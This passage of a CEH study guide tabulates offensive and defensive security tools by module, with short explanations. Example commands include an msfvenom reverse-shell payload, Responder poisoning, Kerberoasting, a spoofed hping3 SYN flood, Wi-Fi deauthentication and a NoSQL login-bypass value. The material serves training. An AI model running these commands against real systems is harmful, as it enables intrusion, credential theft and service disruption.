| **Responder** | Listens for **LLMNR (5355)**, **NBT-NS (137)**, and **mDNS (5353)** name-resolution broadcasts and spoofs replies to capture **NetNTLMv2** challenge-responses. | **Use Case:** Capturing internal Windows domain hashes on a local broadcast segment when DNS fails (or relaying them via `ntlmrelayx`).<br>**Example:** `sudo responder -I eth0 -wd` |
| **Mimikatz** | Interacts with Windows **LSASS** process memory and Kerberos APIs to dump plaintext/NT hashes, inject tickets (**Pass-the-Ticket**), and forge **Golden/Silver Tickets**. | **Use Case:** Post-exploitation credential harvesting (`sekurlsa::logonpasswords`) and forging persistence tickets when `krbtgt` hash is compromised. |
| **Rubeus** | Pure C# toolkit wrapping Windows Kerberos APIs to request TGTs/TGSs, perform **AS-REP Roasting**, **Kerberoasting**, and **S4U delegation** abuse. | **Use Case:** Fileless in-memory AD Kerberos attacks executed via C2 beacons without touching disk.<br>**Example:** `Rubeus.exe kerberoast /outfile:hashes.txt` |
| **Impacket Suite** | Collection of Python scripts implementing SMB, MSRPC, Kerberos, and TDS natively (`secretsdump.py`, `GetNPUsers.py`, `GetUserSPNs.py`, `psexec.py`, `ntlmrelayx.py`). | **Use Case:** Remote Linux-to-Windows AD attacks—DCSync dumping, AS-REP/Kerberoasting, NTLM relaying, and remote execution.<br>**Example:** `impacket-GetUserSPNs corp.local/user:pass -request` |
| **BloodHound / SharpHound** | `SharpHound` collects AD ACLs, sessions, and group memberships; `BloodHound` imports them into **Neo4j** to compute shortest **graph attack paths** to Domain Admin. | **Use Case:** Finding non-obvious privilege escalation chains (e.g., `GenericWrite` -> `WriteDACL` -> `DCSync`). |
| **Metasploit (`msfconsole` / `msfvenom`)** | Modular exploitation framework pairing exploit modules with **Meterpreter** in-memory payloads; `msfvenom` builds standalone shellcode/executables. | **Use Case:** Validating exploitable CVEs, pivoting through compromised hosts (`autoroute`), and generating lab payloads.<br>**Example:** `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.2 LPORT=4444 -f exe > shell.exe` |

### C. Privilege Escalation, Persistence, Steganography & Forensics

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **LinPEAS / WinPEAS** | Automated local enumeration scripts scanning SUID binaries, sudo rules, cron jobs, unquoted service paths, tokens, and misconfigured permissions. | **Use Case:** Rapidly identifying local **Privilege Escalation** vectors after gaining an initial low-privileged shell. |
| **Sysinternals (`Autoruns`, `Procmon`, `Process Explorer`)** | Official Microsoft utilities exposing signed/unsigned startup persistence keys, live syscalls/registry/file writes, and DLLs/handles. | **Use Case:** Blue Team threat hunting for malicious **Run keys**, WMI persistence, or injected processes; Red Team checking defensive visibility. |
| **Steghide / OpenStego / Snow** | Embeds encrypted payloads inside **least-significant bits (LSBs)** of images/audio (`Steghide`) or trailing whitespace (`Snow`). | **Use Case:** Covert data exfiltration / steganography challenges and testing DLP inspection controls. |
| **`wevtutil` / `auditpol` / `shred`** | Windows/Linux utilities managing Security Event Logs, audit policies, and secure multi-pass file overwriting. | **Use Case:** Understanding anti-forensic log-tampering indicators (e.g., **Event ID 1102** Security Log cleared) to trigger high-severity SOC alerts. |

---

## 8. Module 07: Malware Threats

Module 07 covers both **adversary tradecraft (payloads/C2)** and **malware analysis & SOC detection engineering**.

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **`strings` / `file` / `rabin2`** | Extracts printable ASCII/UTF-16 sequences, magic bytes, ELF/PE headers, and section names without executing the binary. | **Use Case:** First-pass static triage to spot hardcoded C2 URLs, PDB debug paths, suspicious API imports, or packed sections. |
| **PEStudio / Detect It Easy (DIE)** | Inspects Windows **PE headers**, **Import Address Table (IAT)** APIs (e.g., `VirtualAlloc`, `WriteProcessMemory`), section **entropy**, and packer signatures. | **Use Case:** Quickly scoring whether an unknown `.exe`/`.dll` is packed/obfuscated (high entropy `>7.0`) or uses process-injection APIs. |
| **Ghidra / IDA Pro** | Disassemblers and **decompilers** converting compiled machine code into assembly graphs and readable pseudo-C code. | **Use Case:** Deep static reverse engineering to reconstruct malware C2 protocols, decryption keys, and kill-switch logic. |
| **x64dbg / OllyDbg** | User-mode Windows debuggers allowing breakpoints, register editing, and memory dumping at runtime. | **Use Case:** Stepping past anti-analysis checks and dumping **unpacked payloads** directly from memory after a loader decrypts itself. |
| **Procmon / Regshot / FakeNet-NG** | `Regshot` diffs registry/filesystem snapshots; `Procmon` logs live syscalls; `FakeNet-NG` simulates DNS/HTTP/SMTP locally so malware reveals C2 beacons safely. | **Use Case:** Dynamic behavioral analysis inside an isolated air-gapped malware lab VM. |
| **YARA** | Rule-based pattern engine matching **hex byte sequences**, regexes, strings, and PE conditions across files or live process memory. | **Use Case:** Writing deterministic SOC/DFIR detection rules for webshells, ransomware families, or Cobalt Strike beacons.<br>**Example:** `yara -r webshell_rules.yar /var/www/html` |
| **VirusTotal / ANY.RUN / Hybrid Analysis** | Multi-engine hash/file reputation lookup and interactive cloud sandboxes capturing process trees, PCAPs, and MITRE TTPs. | **Use Case:** Rapid SOC triage of suspicious email attachments or unknown hashes (never upload confidential internal binaries to public clouds!). |
| **Cobalt Strike** | Commercial adversary-simulation **Command & Control (C2)** framework using **Malleable C2 profiles** to disguise Beacon traffic as normal HTTPS/DNS. | **Use Case:** Red Team full-scope adversary emulation; Blue Teams study Beacon sleep jitter, named pipes, and unbacked memory injection to build detections. |

### AI-Based Malware Threats & AI-Powered Detection Tools (CEHv13)

| Tool / Malware | Category & Mechanics (Why & How It Works) | Security Significance & Use Case |
| :--- | :--- | :--- |
| **BlackMamba** | **AI Polymorphic Malware:** Keylogger that queries an LLM API at runtime to synthesize fresh Python execution payloads in memory—no static payload resides on disk. | **Significance:** Demonstrates how **LLM-generated polymorphism** bypasses traditional hash/YARA AV signatures, requiring behavioral EDR. |
| **FakeGPT** | **AI-Lure Malware:** Malicious ChatGPT-themed Chrome extension hijacking Facebook Business Ad account tokens and Graph API access. | **Significance:** Exploits user trust in popular GenAI brands to steal cloud/ad-platform session credentials. |
| **DeepLocker** | **AI-Targeted Concealment:** Encrypts a malicious payload behind a **Deep Neural Network (DNN)** trigger that only decrypts when matching specific victim facial/voice/geo features. | **Significance:** Defeats sandbox analysis—the payload stays dormant and unreadable inside sandboxes because the target condition isn't met. |
| **Malware.AI (`malware.ai`)** | **Defensive Deep-Learning Analyzer:** Converts unknown binary files into graphical visual representations, runs dimensional reduction + **Deep Learning**, and correlates against known campaigns. | **Use Case:** **Signatureless zero-day malware detection** and automated campaign attribution with a maliciousness risk score. |
| **Cynet Next-Gen AV (NGAV)** | Uses **unsupervised machine learning** to inspect memory execution and terminate fileless malware, ransomware, and zero-day script attacks. | **Use Case:** Detecting fileless PowerShell/WMI threats that never write an `.exe` to disk. |
| **CrowdStrike Falcon Insight XDR / Sophos Intercept X / Bitdefender GravityZone** | Cloud-native **AI-powered EDR/XDR** platforms combining behavioral ML models, memory-injection telemetry, and global threat intel. | **Use Case:** Enterprise real-time threat hunting, ransomware rollback, and detecting AI-generated/fileless payloads. |

---

## 9. Module 08: Sniffing

Sniffing tools operate at **Layer 2/3** via **promiscuous mode** (capturing all frames hitting the NIC) or active **Man-in-the-Middle (MITM)** attacks that force traffic through the attacker's host. See [Module 08 Notes](./2026-10-27-ceh-master-class-notes.md#6-module-08-sniffing-snooping-spoofing--network-attacks).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Wireshark** | GUI packet analyzer using `libpcap`/`Npcap` with 1,000+ protocol dissectors, display filters (`http.request`, `tcp.flags.syn==1`), and **Follow TCP Stream**. | **Use Case:** Deep forensic inspection of captured `.pcap` files to extract cleartext creds, analyze TLS handshakes, or spot ARP spoofing. |
| **TShark** | Headless CLI sibling of Wireshark supporting the exact same display filters and `-T fields` extraction for scripting. | **Use Case:** Automated SOC pipelines slicing massive PCAPs on remote Linux servers.<br>**Example:** `tshark -r cap.pcap -Y "dns.qry.name" -T fields -e dns.qry.name` |
| **`tcpdump`** | Lightweight, ubiquitous POSIX CLI packet sniffer applying kernel-level **BPF filters** for minimal CPU overhead. | **Use Case:** Capturing live network traffic directly on headless Linux servers or firewalls for later Wireshark analysis.<br>**Example:** `tcpdump -i eth0 -nn -w capture.pcap port 80 or port 443` |
| **Bettercap** | Modern Go-based modular MITM framework performing **ARP spoofing**, **DNS spoofing**, **HTTP proxy injection**, and **BLE/Wi-Fi** attacks. | **Use Case:** Demonstrating cleartext credential interception (`net.sniff`) and HSTS downgrade/DNS spoofing in segmented lab VLANs. |
| **Ettercap** | Classic GUI/CLI MITM suite supporting ARP poisoning, ICMP redirect, DHCP spoofing, and custom packet-modification filters. | **Use Case:** Intercepting and modifying unencrypted LAN traffic between victim and default gateway in lab exercises. |
| **`macof` (dsniff) / Yersinia** | `macof` floods switches with thousands of random source MACs to overflow the **CAM table** (forcing hub-like broadcast flooding); `Yersinia` attacks **STP, CDP, DTP, DHCP**. | **Use Case:** Testing Layer 2 switch hardening (**Port Security**, **BPDU Guard**, **DHCP Snooping**). |
| **`macchanger` / `arpwatch`** | `macchanger` spoofs interface MAC addresses to bypass static MAC ACLs; `arpwatch` is a defensive daemon alerting on new IP-to-MAC flips. | **Use Case:** Red Team bypassing basic MAC filtering vs. Blue Team detecting rogue devices and ARP cache poisoning. |

---

## 10. Module 09: Social Engineering

Social engineering tools target **human psychology** and **authentication flows** (especially MFA bypass via reverse proxies).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Social-Engineer Toolkit (SET)** | Python menu-driven framework automating spear-phishing emails, cloned credential-harvesting websites, and malicious USB/media payloads. | **Use Case:** Rapid setup of controlled social-engineering awareness demonstrations in training labs. |
| **Gophish** | Open-source enterprise phishing framework with web UI, custom SMTP profiles, landing page cloning, and click/submit telemetry tracking. | **Use Case:** Running authorized corporate phishing resilience campaigns and measuring user click/reporting rates. |
| **Evilginx2 / Modlishka** | **Adversary-in-the-Middle (AiTM)** reverse proxy sitting between victim and real identity provider (M365/Okta), relaying TLS and capturing **session cookies** post-MFA. | **Use Case:** Demonstrating why traditional push/OTP MFA fails against AiTM and why **FIDO2/WebAuthn** (origin-bound keys) is required. |
| **Sherlock / Maigret** | Queries hundreds of social media and web platforms for matching usernames to correlate a target's digital footprint. | **Use Case:** Open-source pretext research during authorized Red Team OSINT to understand target roles and habits. |
| **DeepFaceLab / Vidnoz / Synthesia / Deepfakesweb / Deepbrain AI / Hoodem** | **AI Deepfake Video Tools** using **Convolutional Neural Networks (CNNs)** and **GANs** to swap faces or synthesize realistic video impersonations from sample clips. | **Significance:** Used in executive impersonation fraud and fake tech-support/software-crack YouTube lures; defenders require out-of-band verification. |
| **VEED.IO / ElevenLabs / Resemble.AI / Murf.AI / PlayHT / voice.ai** | **AI Voice Cloning Tools** training neural speech-synthesis (`CNN`/`RNN`) models on short audio recordings to clone a target's cadence and tone. | **Significance:** Enables convincing **AI vishing** (voice phishing) targeting helpdesks or finance teams for wire transfers/MFA resets. |

---

## 11. Module 10: Denial-of-Service

DoS/DDoS tools exhaust **bandwidth (volumetric)**, **OS/firewall state tables (protocol)**, or **web server worker threads (Layer 7)**.

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Hping3 (Flood Mode)** | Uses `--flood` and `--rand-source` to transmit raw **TCP SYN**, **UDP**, or **ICMP** packets at maximum interface rate with spoofed IPs. | **Use Case:** Validating **SYN cookies (`net.ipv4.tcp_syncookies`)** and firewall rate-limiting in an isolated stress-test lab.<br>**Example:** `hping3 -S --flood --rand-source -p 80 10.10.10.50` |
| **Slowloris** | Opens hundreds of HTTP connections and sends **incomplete HTTP headers** (`X-a: b\r\n` without final `\r\n\r\n`) every few seconds to hold server threads open indefinitely. | **Use Case:** Low-bandwidth **Layer 7 thread exhaustion** testing against Apache/threaded servers (mitigated by reverse proxies/timeouts). |
| **LOIC / HOIC** | GUI stress-testers; **LOIC** floods single TCP/UDP/HTTP targets, while **HOIC** adds multi-threaded HTTP floods plus **booster scripts** (randomizing User-Agents/Referers). | **Use Case:** Studying volumetric/HTTP flood signatures in CEH DoS labs and tuning WAF/IPS rate-limiting thresholds. |
| **T50** | High-speed multi-protocol packet injector capable of firing simultaneous TCP, UDP, ICMP, GRE, and EGP floods. | **Use Case:** Stress-testing router/firewall state tables (`conntrack`) and IDS throughput under mixed-protocol load. |
| **GoldenEye / R.U.D.Y.** | `GoldenEye` abuses HTTP Keep-Alive + cache-control headers; `R.U.D.Y.` sends huge `Content-Length` POSTs one byte at a time (**Slow POST**). | **Use Case:** Testing web application server body-read timeouts and WAF Layer 7 DoS protections. |

---

## 12. Module 11: Session Hijacking

Session hijacking intercepts, predicts, or steals **Layer 4 TCP sequence numbers** or **Layer 7 session tokens/cookies**. See [Burp vs Caido Architecture](./2026-10-27-ceh-master-class-notes.md#9-module-11-session-hijacking--web-proxies).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Burp Suite (Proxy, Sequencer, Repeater)** | Intercepts HTTP/S traffic via a local TLS MITM CA; **Sequencer** runs statistical **FIPS randomness tests** on captured session tokens. | **Use Case:** Testing whether session IDs are predictable, replaying stolen cookies, and checking `HttpOnly`/`Secure`/`SameSite` flags. |
| **Caido** | Lightweight **Rust-based** web auditing proxy featuring non-blocking UI, **HTTPQL** query filtering, and fast Automate/Replay workflows. | **Use Case:** High-throughput interception and session token manipulation on resource-constrained or large engagements. |
| **OWASP ZAP** | Free open-source intercepting proxy and automated scanner supporting scripting, session token tracking, and CI/CD headless runs. | **Use Case:** Auditing session fixation, weak cookie attributes, and CSRF protections without commercial licensing. |
| **Cookie-Editor / Ferret & Hamster** | Browser extension for viewing/editing live session cookies; `Ferret`+`Hamster` is the classic CEH pair demonstrating **HTTP sidejacking** over open Wi-Fi. | **Use Case:** Rapidly swapping JWT/session cookies during privilege-escalation/IDOR testing or demonstrating why HTTPS everywhere matters. |
| **Ettercap / Bettercap** | Intercepts unencrypted Layer 4/7 traffic via ARP spoofing to extract session tokens or inject TCP RST/payloads mid-stream. | **Use Case:** Demonstrating Layer 4 TCP sequence hijacking and cleartext cookie theft on legacy unencrypted LAN apps. |

---

## 13. Module 12: Evading IDS, Firewalls, and Honeypots

Module 12 pairs **defensive inspection/deception infrastructure** with **evasion testing techniques** (fragmentation, proxying, timing).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Snort** | Classic **signature-based NIDS/NIPS** matching packet headers (`alert tcp any any -> ...`) and payload patterns (`content:`, `pcre:`) against rule sets. | **Use Case:** Detecting port scans (Xmas/NULL), known exploit payloads, and writing custom SOC network detection rules. |
| **Suricata** | Multi-threaded NIDS/NIPS/NSM engine supporting Snort syntax plus native **HTTP/TLS/DNS/SMB protocol parsers** and EVE JSON telemetry. | **Use Case:** High-throughput enterprise IDS/IPS feeding structured JSON alerts directly into Splunk or Elastic SIEM. |
| **Zeek (formerly Bro)** | **Passive Network Security Monitor** turning raw traffic into rich, correlated event logs (`conn.log`, `dns.log`, `http.log`, `ssl.log`) without signatures. | **Use Case:** Threat hunting for anomalous beaconing, long-duration connections, and JA3 TLS fingerprints. |
| **Palo Alto NGFW** | Layer 7 Next-Generation Firewall inspecting traffic via **App-ID** (application), **User-ID** (AD identity), and **Content-ID** (AV/IPS/URL filtering). | **Use Case:** Blocking evasive tools tunneled over port 443/80 (e.g., Tor or SSH-over-443) regardless of port number. |
| **Cowrie / Kippo / Honeyd** | `Cowrie` emulates a fake **SSH/Telnet** filesystem and logs every attacker command/download; `Honeyd` simulates virtual network hosts/OS stacks. | **Use Case:** Deception engineering—detecting lateral movement early and harvesting live attacker TTPs and malware samples. |
| **Tor / `fragroute`** | `Tor` bounces TCP streams through 3 encrypted **onion-routing relays**; `fragroute` intercepts outbound packets to apply IP fragmentation/overlap tests. | **Use Case:** Red Team attribution masking (Tor) and testing whether an IDS properly reassembles overlapping IP fragments (`fragroute`). |
| **Splunk / Elastic (Kibana)** | Enterprise **SIEM** platforms indexing logs from firewalls, DNS, Zeek, and EDR to run correlation queries (**SPL** / **KQL**) and **ML behavioral anomaly rules**. | **Use Case:** Correlating multi-stage attacks (e.g., high RST ratios + AXFR attempts + Event ID 4625 spikes) and spotting **UEBA** anomalies. |
| **Dynamic LLM-API Polymorphic Loader (ChatGPT API + Python)** | Evasion pattern studied in CEHv13 where malware embeds a Python interpreter and queries an LLM API at runtime to generate fresh file-search/encryption code. | **Significance:** Demonstrates why static signatures and basic **AMSI** pattern matching fail against runtime-generated code, requiring **behavioral EDR** & **egress TLS inspection**. |

---

## 14. Module 13: Hacking Web Servers

Module 13 targets the **underlying web server software** (Apache, Nginx, IIS), virtual hosts, exposed directories, CMS cores, and TLS stacks.

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Gobuster / Feroxbuster / Dirb** | Brute-forces hidden web directories, backup files (`.bak`, `.git`), and **Virtual Hosts (`Host:` header)** using wordlists and HTTP status filtering. | **Use Case:** Discovering unlinked `/admin`, `/backup.zip`, or `.git/HEAD` exposures on a web server.<br>**Example:** `gobuster dir -u http://target.com -w common.txt -x php,bak,txt` |
| **Wappalyzer / WhatWeb** | Fingerprints web server frameworks, CMS versions, CDNs, and JS libraries via HTTP headers (`Server`, `X-Powered-By`), cookies, and DOM signatures. | **Use Case:** Identifying exact web stack versions (e.g., Apache 2.4.49, PHP 8.1) to search for known CVEs. |
| **WPScan** | Specialized WordPress scanner enumerating vulnerable **plugins, themes, XML-RPC endpoints, and usernames** via the WP REST API. | **Use Case:** Auditing WordPress web servers for outdated vulnerable plugins.<br>**Example:** `wpscan --url https://blog.target.com --enumerate vp,u` |
| **`curl` / HTTPie** | CLI HTTP clients allowing raw control over methods (`PUT`, `DELETE`, `TRACE`), custom headers (`X-Forwarded-For`), and cookies. | **Use Case:** Testing **HTTP verb tampering**, header-based IP spoofing bypasses, and grabbing exact raw server responses.<br>**Example:** `curl -i -X OPTIONS http://target.com` |
| **TestSSL.sh / SSLScan** | Connects directly via TLS to probe supported protocols (`SSLv3`, `TLS 1.0`), weak ciphers (`RC4`, `CBC`), Heartbleed, and certificate expiry. | **Use Case:** Auditing web server cryptographic posture without needing an external scanner.<br>**Example:** `testssl.sh https://target.com:443` |

---

## 15. Module 14: Hacking Web Applications

Module 14 targets **application business logic and OWASP Top 10 flaws** (XSS, CSRF, SSRF, IDOR, XXE, broken auth). See [35 Web Attacks Catalog](./2026-10-27-ceh-master-class-notes.md#12-the-complete-catalog-of-35-web-application-attacks).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Burp Suite (Intruder & Collaborator)** | **Intruder** automates parameter fuzzing (`Sniper`, `Battering Ram`, `Pitchfork`, `Cluster Bomb`); **Collaborator** provides an external DNS/HTTP listener for **Out-of-Band (OOB)** SSRF/XXE verification. | **Use Case:** Testing IDOR ranges, credential stuffing pairs, and confirming blind SSRF/XXE via OOB DNS callbacks. |
| **OWASP ZAP** | Performs automated crawling (**Traditional + AJAX Spider** for React/Angular SPAs), passive header checks, and active vulnerability scanning. | **Use Case:** Integrating automated DAST security gates directly into DevSecOps CI/CD pipelines. |
| **`ffuf` / Wfuzz** | Ultra-fast Go/Python fuzzers substituting the `FUZZ` keyword anywhere in a URL, HTTP header, POST body, or cookie. | **Use Case:** Fuzzing API parameters, JSON keys, HTTP Host headers, and numeric IDOR identifiers at thousands of requests/sec.<br>**Example:** `ffuf -u http://target.com/api/user?id=FUZZ -w ids.txt -mc 200` |
| **Dalfox / XSStrike** | Context-aware **XSS scanners** analyzing HTML/JS reflection context, DOM sinks, and WAF filtering to craft working payloads. | **Use Case:** Rapidly verifying Reflected and DOM-based XSS across parameterized endpoints.<br>**Example:** `dalfox url "http://target.com/search?q=test"` |
| **BeEF (Browser Exploitation Framework)** | Hosts a JS hook (`hook.js`); once a victim executes XSS, the attacker's BeEF server issues live browser commands (keylogging, internal LAN probing). | **Use Case:** Demonstrating the post-exploitation impact of Stored/Reflected XSS beyond a simple `alert(1)` popup. |
| **Postman / `jwt_tool`** | `Postman` imports OpenAPI/Swagger collections for structured API testing; `jwt_tool` audits **JWTs** for `alg=none`, RS256->HS256 confusion, and weak HMAC secrets. | **Use Case:** Testing REST/GraphQL **BOLA/IDOR** authorization bugs and forging weak JSON Web Tokens. |

---

## 16. Module 15: SQL Injection

Module 15 focuses on exploiting **improperly concatenated database queries** (SQL and NoSQL). See [SQLMap & NoSQLMap Deep Dive](./2026-10-31-ceh-advanced-domains-notes.md#3-data-tier-exploitation--character-encoding-mechanics).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **SQLMap** | Automates SQLi detection and database dumping across all 6 techniques (**`B`oolean-blind, `E`rror-based, `U`nion, `S`tacked, `T`ime-based, inline `Q`ueries**) with `--tamper` WAF evasion scripts. | **Use Case:** Confirming SQL injection from a Burp request file (`-r req.txt`), enumerating DB schemas, or testing `--os-shell`.<br>**Example:** `sqlmap -r req.txt --dbs --batch --tamper=space2comment` |
| **NoSQLMap** | Targets **NoSQL engines (MongoDB/CouchDB)** by injecting JSON/BSON query operators (`$ne`, `$gt`, `$regex`) into POST/JSON payloads. | **Use Case:** Bypassing authentication (`{"password": {"$ne": ""}}`) and extracting fields character-by-character from MongoDB apps. |
| **jSQL Injection / Havij** | Java/Windows GUI tools automating common UNION/Error/Blind SQLi extraction (frequently referenced in CEH courseware). | **Use Case:** Visual demonstration of SQLi database tree extraction in beginner lab environments. |
| **Commix** | Automates detection and exploitation of **OS Command Injection** flaws (blind time-based, file-based, and classic `; id` delimiters). | **Use Case:** Testing unsanitized backend system calls (e.g., web ping/PDF utilities) adjacent to database injection audits. |

---

## 17. Module 16: Hacking Wireless Networks

Wireless tools operate at **802.11 Layer 1/2** using a Wi-Fi adapter capable of **Monitor Mode** (capturing raw 802.11 management/data frames) and **Packet Injection**.

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **`airmon-ng`** | Part of Aircrack-ng suite; kills interfering network managers (`check kill`) and places a compatible wireless NIC into **Monitor Mode** (`wlan0mon`). | **Use Case:** Mandatory Step 1 before sniffing raw 802.11 beacons, probe requests, or WPA2 handshakes.<br>**Example:** `sudo airmon-ng start wlan0` |
| **`airodump-ng`** | Captures raw 802.11 frames across channels, mapping **BSSIDs**, **ESSIDs**, **encryption (WPA2/WPA3)**, connected **Stations**, and **4-way handshakes**. | **Use Case:** Wireless recon and saving captured EAPOL 4-way handshakes to `.cap` files.<br>**Example:** `sudo airodump-ng -c 6 --bssid AA:BB:CC:11:22:33 -w capture wlan0mon` |
| **`aireplay-ng`** | Injects forged 802.11 management frames—most notably **Deauthentication (`-0`)** frames—forcing clients to reconnect and emit a fresh **4-way handshake**. | **Use Case:** Accelerating WPA2 handshake capture (and testing management-frame protection **802.11w / PMF**).<br>**Example:** `sudo aireplay-ng -0 5 -a <AP_MAC> -c <Client_MAC> wlan0mon` |
| **`aircrack-ng`** | Performs offline dictionary/brute-force cracking of **WPA/WPA2-PSK** handshakes (or statistical FMS/PTW cracking of legacy **WEP** IVs). | **Use Case:** Auditing Wi-Fi passphrase strength against captured `.cap` handshakes.<br>**Example:** `aircrack-ng -w rockyou.txt capture-01.cap` |
| **`hcxdumptool` + `hcxpcapngtool`** | Captures **PMKID** frames directly from an AP *without needing a connected client or deauth*, then converts `.pcapng` to Hashcat **`22000`** format. | **Use Case:** Clientless WPA2 auditing and GPU-accelerated cracking via `hashcat -m 22000`.<br>**Example:** `hcxpcapngtool -o hash.22000 dump.pcapng && hashcat -m 22000 hash.22000 rockyou.txt` |
| **Wifite** | Python automation wrapper orchestrating `airmon-ng`, `airodump-ng`, `hcxdumptool`, `reaver`, and `aircrack-ng` against nearby targets. | **Use Case:** Fast automated wireless security assessment across multiple APs in a lab. |
| **Reaver / Bully / Wash** | `Wash` detects APs with **WPS** enabled; `Reaver`/`Bully` exploit WPS's 8-digit PIN design (splitting validation into 4+3 digits -> only 11,000 guesses) or **Pixie-Dust** PRNG flaws. | **Use Case:** Auditing whether corporate/SOHO routers still leave vulnerable WPS enabled. |
| **Kismet** | **Passive** 802.11/Bluetooth/RF sniffer and wireless IDS that logs hidden SSIDs (via client probes), rogue APs, and GPS war-driving tracks without transmitting. | **Use Case:** Stealth wireless site surveys and detecting unauthorized rogue APs or deauth floods. |
| **Fern WiFi Cracker** | GUI Python tool wrapping Aircrack-ng and WPS attacks for WEP/WPA/WPA2 auditing. | **Use Case:** Visual point-and-click wireless auditing in Kali/CEH training labs. |
| **Wifiphisher / Airgeddon / Fluxion** | Spins up an **Evil Twin AP** (cloning target ESSID), deauths clients onto the rogue AP, and serves a fake **captive portal** requesting the Wi-Fi passphrase. | **Use Case:** Bypassing strong uncrackable WPA2 passwords via social engineering when enterprise **802.1X** isn't enforced. |
| **Cisco Adaptive Wireless IPS (wIPS)** | Enterprise centralized wireless intrusion prevention correlating AP sensor telemetry to detect rogue APs, Evil Twins, and deauth attacks, and trigger containment. | **Use Case:** Blue Team enterprise Wi-Fi defense and automated rogue AP suppression. |

---

## 18. Module 17: Hacking Mobile Platforms

Mobile tools inspect **Android (APK/DEX)** and **iOS (IPA/Mach-O)** packages statically and hook application runtimes dynamically. See [Module 17 Notes](./2026-10-31-ceh-advanced-domains-notes.md#5-module-17-mobile-platform-security--malware-engineering).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **ADB (Android Debug Bridge)** | Client-server daemon communicating with Android devices/emulators over USB or TCP/5555 for shell access, `logcat`, APK installation, and port forwarding. | **Use Case:** Accessing device shells, reading leaked tokens in `logcat`, and forwarding Frida/Burp traffic.<br>**Example:** `adb logcat \| grep -i token` |
| **MobSF (Mobile Security Framework)** | All-in-one automated **SAST + DAST** platform decompiling APKs/IPAs to flag hardcoded API keys, insecure permissions, exported components, and weak crypto. | **Use Case:** Rapid baseline mobile app security audit before deeper manual testing. |
| **JADX / Apktool** | `JADX` decompiles Dalvik `.dex` bytecode back into readable **Java source**; `Apktool` decodes `AndroidManifest.xml` and `.smali` for patching/repackaging. | **Use Case:** Static code review for hardcoded secrets (`JADX`) or disabling certificate pinning in `smali` (`Apktool`). |
| **Frida / Objection** | `Frida` injects a V8 JavaScript engine into running processes to **hook methods in memory**; `Objection` wraps Frida with ready-made mobile bypasses. | **Use Case:** Bypassing **SSL/TLS pinning** and **root/jailbreak detection** at runtime so traffic can be proxied through Burp Suite.<br>**Example:** `objection -g com.target.app explore` -> `android sslpinning disable` |
| **Drozer** | Android security assessment framework running an agent inside the device to probe **IPC attack surfaces** (exported Activities, Content Providers, Broadcast Receivers). | **Use Case:** Testing local SQL injection in Content Providers or launching protected Activities without permissions. |

---

## 19. Module 18: IoT and OT Hacking

Module 18 bridges **embedded hardware/firmware reversing** and **Operational Technology (ICS/SCADA)** protocols like **Modbus TCP (502)**. See [Module 18 Notes](./2026-10-31-ceh-advanced-domains-notes.md#6-module-18-iot--operational-technology-ot--scada--plc-security).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Binwalk** | Scans raw firmware `.bin` images for magic byte signatures (SquashFS, CramFS, JFFS2, U-Boot), entropy spikes (encryption), and extracts filesystems (`-e`). | **Use Case:** Unpacking an IoT router/camera firmware image to locate `/etc/shadow`, hardcoded SSH keys, and CGI binaries.<br>**Example:** `binwalk -e firmware.bin` |
| **Firmwalker / FAT (Firmware Analysis Toolkit)** | `Firmwalker` greps extracted firmware trees for keys, URLs, and configs; `FAT` boots extracted embedded Linux images inside **QEMU** for dynamic testing. | **Use Case:** Emulating an ARM/MIPS router web interface locally to test for RCE/SQLi without bricking physical hardware. |
| **`minicom` / `screen` / PulseView** | Terminal serial clients (`115200 8N1`) and logic-analyzer software reading **UART (TX/RX/GND)** electrical signals on PCB headers. | **Use Case:** Connecting via USB-to-TTL adapter to an IoT board's UART header to gain an unauthenticated root console. |
| **OpenOCD / JTAGulator** | `JTAGulator` brute-forces unknown PCB pins to locate **JTAG/SWD** debug interfaces; `OpenOCD` reads/dumps flash memory and debugs CPUs over JTAG. | **Use Case:** Extracting locked firmware directly from microcontroller flash when vendor downloads aren't public. |
| **`modpoll` / Metasploit Modbus** | Sends raw **Modbus TCP (Port 502)** function codes (`01` Read Coils, `03` Read Holding Registers, `05`/`06` Write) with **zero native authentication**. | **Use Case:** Demonstrating unauthenticated PLC register inspection/manipulation inside an **authorized ICS lab**. |
| **Microsoft Defender for IoT / FortiGate Rugged** | `Defender for IoT` uses **passive SPAN-port DPI** to baseline Purdue-model OT protocols safely; `FortiGate Rugged` enforces hardened IT/OT firewall zoning. | **Use Case:** Detecting unauthorized Modbus/DNP3 write commands or rogue engineering workstations without active scanning that could crash fragile PLCs. |

---

## 20. Module 19: Cloud Computing and Containers

Cloud & container tools audit **IAM misconfigurations**, **control-plane APIs**, **container breakouts**, and **cloud workload runtime telemetry**. See [Module 19 Notes](./2026-10-31-ceh-advanced-domains-notes.md#7-module-19-cloud-computing-containers--identity-graph-exploitation).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **ScoutSuite / Prowler** | Multi-cloud **CSPM** auditing tools querying AWS/Azure/GCP read-only APIs against **CIS Benchmarks** (public S3 buckets, permissive Security Groups, missing MFA). | **Use Case:** Comprehensive cloud configuration posture assessment and compliance gap reporting. |
